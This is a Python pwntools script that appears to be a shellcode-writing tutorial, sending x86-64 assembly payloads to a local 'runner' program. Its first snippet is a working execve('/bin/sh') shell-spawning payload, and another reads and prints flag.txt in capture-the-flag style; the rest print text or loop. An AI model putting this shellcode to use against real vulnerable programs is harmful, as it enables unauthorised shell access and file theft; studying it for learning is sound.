from pwn import *

p = process('./runner')

context.arch = 'amd64'
context.endian = 'little'

# This is what I explained in tutorials

shellcode0 = asm('''

mov rax, 0x0068732f6e69622f /* push '/bin/sh\x00'*/
push rax
                
mov rdi, rsp

mov rax, 0x3b
mov rsi, 0
mov rdx, 0
syscall

                

''')

# p.sendline(shellcode1)

# This is Challenge 1: Print Hello World to screen

shellcode1 = asm('''
                 /*push "HELLO WORLD!!!\n\x00"*/
                 mov rax, 0x000a212121444C52
                 push rax
                 mov rax, 0x4F57204F4C4C4548
                 push rax

                 mov rsi, rsp

                 mov rdx, 0xf

                 mov rdi, 1
                 mov rax, 1
                 syscall


''')

# p.sendline(shellcode1)

# This is Challenge 2: Print a user entered string from stdin to stdout (figure out what I did by reversing the below code)

shellcode2 = asm('''

                 /* Allocate 528 bytes on stack to hold data */
                 sub rsp, 0x210

                 mov rax, 0
                 mov rdi, 0
                 mov rsi, rsp
                 mov rdx, 0x210
                 syscall

                 mov rdx, rax
                 mov rax, 1
                 mov rdi, 1
                 syscall

''')

# p.sendline(shellcode2)

# p.sendline('Hello world lol test 1 2 3 4 5 6 7 7 8 9 !!!')

# print(p.recv(528).decode('utf-8'))

# This is Challenge 3: Print the contents of flag.txt


shellcode3 = asm('''

                 /* Open the file */
                 /* push "flag.txt\x00\x00\x00\x00\x00\x00\x00\x00" */
                 mov rax, 0x0000000000000000
                 push rax
                 
                 mov rax, 0x7478742E67616C66
                 push rax

                 mov rax, 2
                 mov rdi, rsp
                 mov rsi, 0x40
                 mov rdx, 0x644
                 syscall

                 /* Check for errors */

                 cmp rax, 0
                 jl error

                 /* Allocate buffer */

                 sub rsp, 0x14 /* 20 bytes */

                 /* Read into buffer */

                 mov rdi, rax
                 mov rsi, rsp
                 mov rdx, 0x14
                 mov rax, 0
                 syscall

                 /* Save the fd */
                 
                 mov rbx, rax

                 /* Print to stdout */

                 mov rdi, 1
                 mov rax, 1
                 syscall

                 /* Close the fd */

                 mov rdi, rbx
                 mov rax, 3
                 syscall

                 /* Exit cleanly */

                 xor rdi, rdi
                 mov rax, 0x3c
                 syscall

                 error:
                 mov rax, 0x3c
                 mov rdi, 1
                 syscall
''')

# p.sendline(shellcode3)

# This is Challenge 4: The loop counter

shellcode4 = asm('''
                 /* Initialize */
                 
                 xor rbx, rbx /* rbx = 0 */
                 sub rsp, 0xa /* 10 bytes */

                 /* While loop */

                 start:

                 cmp rbx, 0xa
                 jge win

                 /* Load "%d\n\x00" in the rax register and push on the stack */

                 xor rax, rax /* rax = 0 */
                 add rax, 0x0a
                 shl rax, 8
                 add rax, 0x30
                 add rax, rbx
                 push rax

                 /* Print Counter */

                 mov rsi, rsp
                 mov rdx, 2
                 mov rdi, 1
                 mov rax, 1
                 syscall

                 /* Update Counter */

                 add rbx, 1
                 pop rax

                 jmp start
                 
                 win:

                 /* Write "You win!\n\x00\x00\x00\x00\x00\x00\x00 */

                 xor rax, rax
                 add rax, 0x0a
                 push rax

                 mov rax, 0x216E697720756F59
                 push rax

                 mov rax, 1
                 mov rdi, 1
                 mov rsi, rsp
                 mov rdx, 9
                 syscall

''')

# p.sendline(shellcode4)

p.interactive()

p.close()
